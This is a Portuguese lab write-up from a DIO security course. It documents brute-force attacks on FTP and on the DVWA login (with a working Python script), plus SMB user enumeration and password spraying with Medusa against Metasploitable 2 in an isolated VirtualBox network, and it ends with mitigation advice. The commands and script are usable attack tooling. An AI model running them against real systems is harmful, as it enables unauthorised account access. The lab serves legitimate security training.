# Laboratório Prático: Ataques de Força Bruta e Enumeração (Kali Linux + Metasploitable 2)

Este repositório documenta um laboratório prático de segurança ofensiva desenvolvido como parte de um desafio da **DIO**, focado em reconhecimento de rede, enumeração de serviços e testes de autenticação (força bruta e *password spraying*) em um ambiente controlado utilizando **Kali Linux** (atacante) e **Metasploitable 2** (alvo).

## 1. Arquitetura e Preparação do Ambiente

O laboratório foi configurado no **VirtualBox** utilizando uma rede privada do tipo **Host-Only**, garantindo isolamento total da rede externa e comunicação direta entre as máquinas virtuais:

* **Máquina Atacante:** Kali Linux (`192.168.56.101`)

* **Máquina Alvo:** Metasploitable 2 (`192.168.56.102`)

* **Principais Ferramentas Utilizadas:** Nmap, Medusa, Python 3 (`requests`), `enum4linux` e `smbclient`.

### Reconhecimento Inicial (Nmap)

Após validar a conectividade entre as VMs, foi realizada uma varredura de portas e serviços no alvo (`192.168.56.102`) com o **Nmap**, identificando os seguintes serviços ativos relevantes para as três etapas do laboratório:

* **Porta 21/TCP:** FTP (`vsFTPd 2.3.4`)

* **Porta 80/TCP:** HTTP (Servidor web hospedando a aplicação **DVWA — Damn Vulnerable Web Application**)

* **Portas 139/TCP e 445/TCP:** NetBIOS / SMB (`Samba 3.0.20-Debian`)

## 2. Etapa 1 — Ataque de Força Bruta no Serviço FTP

### 2.1 Criação das Wordlists

Para os testes iniciais de autenticação, foram geradas listas personalizadas de usuários (`users.txt`) e senhas (`pass.txt`) no diretório de trabalho do Kali Linux.

### 2.2 Execução do Ataque com Medusa

Com as listas preparadas, o **Medusa** foi executado direcionado ao módulo `ftp` do alvo:

```
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp

```

* **Resultado:** O Medusa identificou uma combinação válida para o serviço `vsFTPd 2.3.4`:

  * **Usuário:** `msfadmin`

  * **Senha:** `msfadmin`

### 2.3 Validação de Acesso

Para comprovar o sucesso da credencial obtida, foi realizada uma conexão manual via cliente FTP:

```
ftp 192.168.56.102

```

* **Comprovação (Foto 1):** Após informar o usuário `msfadmin` e a senha `msfadmin`, o servidor retornou `230 Login successful.`, liberando o prompt interativo `ftp>` no sistema remoto UNIX.

## 3. Etapa 2 — Ataque de Força Bruta em Aplicação Web (DVWA)

### 3.1 Mapeamento da Requisição HTTP

1. Acessou-se a página de login da aplicação alvo no navegador (**Foto 2**):

   ```
   http://192.168.56.102/dvwa/login.php
   
   ```

2. Utilizando as ferramentas de desenvolvedor do navegador (`F12` > aba **Network**), foi submetido um teste inicial (`admin` / `admin`) para inspecionar a requisição `POST` enviada ao servidor (**Foto 3**).

3. Na aba **Request** (`Form data`), foram identificados os parâmetros esperados pelo formulário:

   * `username`: `"admin"`

   * `password`: `"admin"`

   * `Login`: `"Login"`

### 3.2 Automação com Script Python (`teste_dvwa.py`)

Durante os testes com o Medusa contra o formulário web (`http`/`web-form`), ocorreram falsos positivos e falhas na detecção da mensagem de retorno (`Login failed`) devido ao comportamento de sessão e redirecionamento da página. Para obter controle preciso sobre os cookies de sessão e o cabeçalho HTTP `Location`, foi desenvolvido o script `teste_dvwa.py` em Python.

#### Instalação da dependência e criação do script:

```
sudo apt install python3-requests
nano teste_dvwa.py

```

#### Código utilizado (`teste_dvwa.py`):

```
import requests
from itertools import product
from urllib.parse import urljoin, urlparse

URL = "http://192.168.56.102/dvwa/login.php"

with open("users.txt") as f:
    usuarios = [x.strip() for x in f if x.strip()]

with open("pass.txt") as f:
    senhas = [x.strip() for x in f if x.strip()]

for usuario, senha in product(usuarios, senhas):

    # Cria uma sessão independente para cada tentativa
    sessao = requests.Session()

    # Primeiro acessa o formulário para obter os cookies
    sessao.get(URL, timeout=10)

    dados = {
        "username": usuario,
        "password": senha,
        "Login": "Login"
    }

    # Envia o formulário sem seguir o redirecionamento
    resposta = sessao.post(
        URL,
        data=dados,
        allow_redirects=False,
        timeout=10
    )

    destino = resposta.headers.get("Location", "")
    destino = urlparse(urljoin(URL, destino)).path

    if destino.endswith("/index.php"):
        print(f"[SUCESSO] Usuario: {usuario} | Senha: {senha}")

    elif destino.endswith("/login.php"):
        print(f"[FALHA] Usuario: {usuario}")

    else:
        print(f"[INDEFINIDO] Usuario: {usuario} | HTTP: {resposta.status_code}")

    sessao.close()

```

#### Execução e Resultado:

```
python3 teste_dvwa.py

```

* **Comprovação (Foto 4):** O script validou o redirecionamento para `/index.php` e retornou com precisão a credencial válida:

  * `[SUCESSO] Usuario: admin | Senha: password`

## 4. Etapa 3 — Enumeração e Password Spraying no Serviço SMB

### 4.1 Enumeração de Usuários com `enum4linux`

Para mapear contas e compartilhamentos expostos pelo serviço Samba no alvo, utilizou-se o `enum4linux` com a flag `-a` (enumeração completa), salvando a saída em arquivo para análise (**Foto 5** e **Foto 6**):

```
enum4linux -a 192.168.56.102 | tee enum4_output.txt
less enum4_output.txt

```

Na análise do arquivo `enum4_output.txt` (**Foto 7**), foi extraída a lista de usuários locais do sistema e respectivos RIDs (incluindo contas de serviço e usuários válidos como `user`, `msfadmin`, `service`, `root`, `postgres`, `mysql`, `tomcat55`, entre outros), além da seção de enumeração de compartilhamentos (`Share Enumeration on 192.168.56.102`).

### 4.2 Preparação das Listas para SMB

Com base nos usuários enumerados, foram criadas listas enxutas e direcionadas para um ataque de *password spraying* (**Foto 8**):

```
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > smb_spray.txt
ls

```

### 4.3 Ataque com Medusa (`smbnt`)

O Medusa foi executado contra o módulo `smbnt` utilizando 2 threads simultâneas (`-t 2`) e timeout de `30` (`-T 30`) (**Foto 9**):

```
medusa -h 192.168.56.102 -U smb_users.txt -P smb_spray.txt -M smbnt -t 2 -T 30

```

* **Resultado obtido:**

  ```
  ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
  
  ```

### 4.4 Validação de Acesso aos Compartilhamentos com `smbclient`

Para confirmar que a credencial descoberta possuía acesso efetivo ao servidor SMB, listaram-se os compartilhamentos disponíveis usando o `smbclient` (**Foto 10**):

```
smbclient -L //192.168.56.102 -U msfadmin

```

* **Resultado obtido:** Após autenticar com a senha `msfadmin` no domínio/grupo `WORKGROUP`, foram listados os compartilhamentos do servidor `METASPLOITABLE` (`Samba 3.0.20-Debian`):

  * `print$` (`Disk`) — Printer Drivers

  * `tmp` (`Disk`) — `oh noes!`

  * `opt` (`Disk`)

  * `IPC$` (`IPC`) — IPC Service

  * `ADMIN$` (`IPC`) — IPC Service

  * `msfadmin` (`Disk`) — Home Directories

## 5. Recomendações de Mitigação e Defesa

Para proteger ambientes reais contra as técnicas exploradas neste laboratório (enumeração, força bruta e *password spraying*), recomenda-se a aplicação de controles em camadas:

### 5.1 Medidas Gerais (Aplicáveis a Todos os Serviços)

* **Política de Senhas Fortes e Únicas:** Proibir senhas padrão, previsíveis ou iguais ao nome de usuário (como `msfadmin:msfadmin` e `admin:password`), exigindo comprimento adequado, complexidade e rotação quando necessário.

* **Bloqueio de Tentativas e *Rate Limiting*:** Implementar mecanismos como **Fail2Ban**, bloqueio temporário de contas ou atraso progressivo (*exponential backoff*) após múltiplas falhas de autenticação consecutivas.

* **Monitoramento Centralizado e Alertas:** Coletar e monitorar logs de autenticação (`/var/log/auth.log`, logs do Samba, FTP e servidor web) em um SIEM ou ferramenta de auditoria para identificar picos anômalos de falhas de login vindas de um mesmo IP.

* **Segmentação e Firewall:** Restringir o acesso administrativo e de serviços internos apenas a redes confiáveis ou VPNs, desativando serviços legados ou desnecessários.

### 5.2 Mitigações Específicas por Serviço

* **FTP:**

  * Substituir o FTP tradicional por **SFTP** (via SSH) ou **FTPS** (FTP sobre TLS), evitando o tráfego de credenciais e arquivos em texto claro.

  * Desativar o acesso anônimo e restringir quais usuários locais têm permissão de login no servidor FTP.

* **Aplicações Web (Formulários de Autenticação):**

  * Implementar *rate limiting* por IP e por conta na rota de login.

  * Utilizar **Autenticação Multifator (MFA)** e desafios como **CAPTCHA** após tentativas falhas.

  * Retornar mensagens de erro genéricas (ex.: *"Usuário ou senha inválidos"*) para impedir a enumeração de contas válidas.

  * Utilizar tokens anti-CSRF e cookies com flags `HttpOnly`, `Secure` e `SameSite`.

* **SMB / Samba:**

  * Desativar o acesso anônimo (`null sessions`) e restringir a enumeração remota de usuários e compartilhamentos (`restrict anonymous`).

  * Desabilitar protocolos obsoletos como o **SMBv1**, exigindo SMBv2/SMBv3 com assinatura de pacotes (*SMB Signing*).

  * Aplicar políticas de bloqueio de conta calibradas para conter *password spraying* sem causar negação de serviço (*lockout*) em usuários legítimos.